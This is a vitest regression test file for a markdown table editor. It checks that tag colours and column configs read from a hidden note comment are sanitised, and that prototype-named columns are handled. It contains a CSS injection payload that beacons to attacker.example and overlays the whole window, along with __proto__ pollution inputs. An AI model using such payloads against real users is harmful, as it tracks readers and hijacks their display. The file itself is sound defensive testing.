import { describe, it, expect } from "vitest";
import { splitDelimiterConfig, splitTableBlock, joinTableBlock, getChipStyle } from "../../alt-text-editor/src/livePreview";
import { sanitizeTableConfig, columnOptions, safeTagColor, FALLBACK_TAG_COLOR, TAG_PALETTE } from "../../alt-text-editor/src/tableOps";

// The hidden `<!-- table-columns: … -->` line is note text anyone can hand you. Its tag
// colour went into the chip as a style string, so a `;` in it added declarations of its
// own: a background image from any https host (a read receipt on open) and a fixed
// overlay across the window. And a column that wasn't a list threw while the table drew.

const EVIL = "#000;background-image:url(https://attacker.example/r.png?u=victim);position:fixed;inset:0;z-index:2147483647;x:";
const evilLine = `<!-- table-columns: ${JSON.stringify({ Status: [{ value: "Done", color: EVIL }] })} -->`;

describe("a tag colour from the note never reaches CSS as written", () => {
  it("the audit's PoC: the colour is dropped to grey, the chip style holds one value per property", () => {
    const { config } = splitDelimiterConfig(evilLine);
    const color = config!.Status[0].color;
    expect(color).toBe(FALLBACK_TAG_COLOR);
    const style = getChipStyle(color);
    for (const v of Object.values(style)) {
      expect(v).not.toMatch(/[;:()]|url/);
    }
  });

  it("getChipStyle checks the colour itself too", () => {
    const style = getChipStyle(EVIL);
    expect(JSON.stringify(style)).not.toContain("url(");
    expect(style.color).toBe(FALLBACK_TAG_COLOR);
  });

  it("the column window gets the cleaned colour, and writes it back cleaned", () => {
    const raw = `${evilLine}\n| Status |\n| --- |\n| Done |`;
    const block = splitTableBlock(raw);
    expect(block.config).toEqual({ Status: [{ value: "Done", color: FALLBACK_TAG_COLOR }] });
    expect(joinTableBlock(block.header, block.delim, block.rows, block.config)).not.toContain("url(");
  });

  it("hex colours as the app writes them pass as they are", () => {
    for (const c of [...TAG_PALETTE, "#3a7", "#A46500"]) expect(safeTagColor(c)).toBe(c);
  });

  it("anything else is grey", () => {
    for (const c of ["red", "rgb(1,2,3)", "#12345", "#1234567", "#ggg", " #fff", "#fff ", "", "url(x)", 5, null, undefined, {}]) {
      expect(safeTagColor(c)).toBe(FALLBACK_TAG_COLOR);
    }
  });
});

describe("sanitizeTableConfig — a malformed config is a smaller config, not a crash", () => {
  it("a column that isn't a list is left out", () => {
    expect(sanitizeTableConfig({ Status: 5, Tags: "x", Due: { value: "a" }, Ok: [] })).toEqual({ Ok: [] });
  });

  it("options without a string value are left out, a missing colour is grey", () => {
    expect(sanitizeTableConfig({ S: [null, 5, "a", { value: 5, color: "#fff" }, { color: "#fff" }, { value: "a" }, { value: "b", color: "#fff", extra: 1 }] }))
      .toEqual({ S: [{ value: "a", color: FALLBACK_TAG_COLOR }, { value: "b", color: "#fff" }] });
  });

  it("a config that isn't an object is empty", () => {
    for (const raw of [null, 5, "x", [], [{ value: "a", color: "#fff" }], true]) expect(sanitizeTableConfig(raw)).toEqual({});
  });

  it("a column named __proto__ doesn't reach the prototype", () => {
    const out = sanitizeTableConfig(JSON.parse('{"__proto__":[{"value":"a","color":"#fff"}],"S":[]}'));
    expect(Object.getPrototypeOf(out)).toBe(Object.prototype);
    expect(Object.keys(out)).toEqual(["S"]);
  });

  it("the config line is read through it: a bad column no longer comes back as is", () => {
    const { config } = splitDelimiterConfig('<!-- table-columns: {"Status":5,"Tag":[{"value":"x","color":"#529e72"}]} -->');
    expect(config).toEqual({ Tag: [{ value: "x", color: "#529e72" }] });
    // Unparseable JSON is still no config at all.
    expect(splitDelimiterConfig("<!-- table-columns: {bad -->").config).toBeNull();
  });
});

describe("columnOptions — a column's own options only", () => {
  const config = sanitizeTableConfig({ Status: [{ value: "Done", color: "#529e72" }] });

  it("finds the column's options", () => {
    expect(columnOptions(config, "Status")).toEqual([{ value: "Done", color: "#529e72" }]);
  });

  it("a column named after an Object method has none (its function made .find throw)", () => {
    for (const name of ["constructor", "toString", "hasOwnProperty", "__proto__", "valueOf"]) {
      expect(columnOptions(config, name)).toBeNull();
    }
  });

  it("no config, no options", () => {
    expect(columnOptions(null, "Status")).toBeNull();
    expect(columnOptions(undefined, "Status")).toBeNull();
    expect(columnOptions({}, "Status")).toBeNull();
  });
});
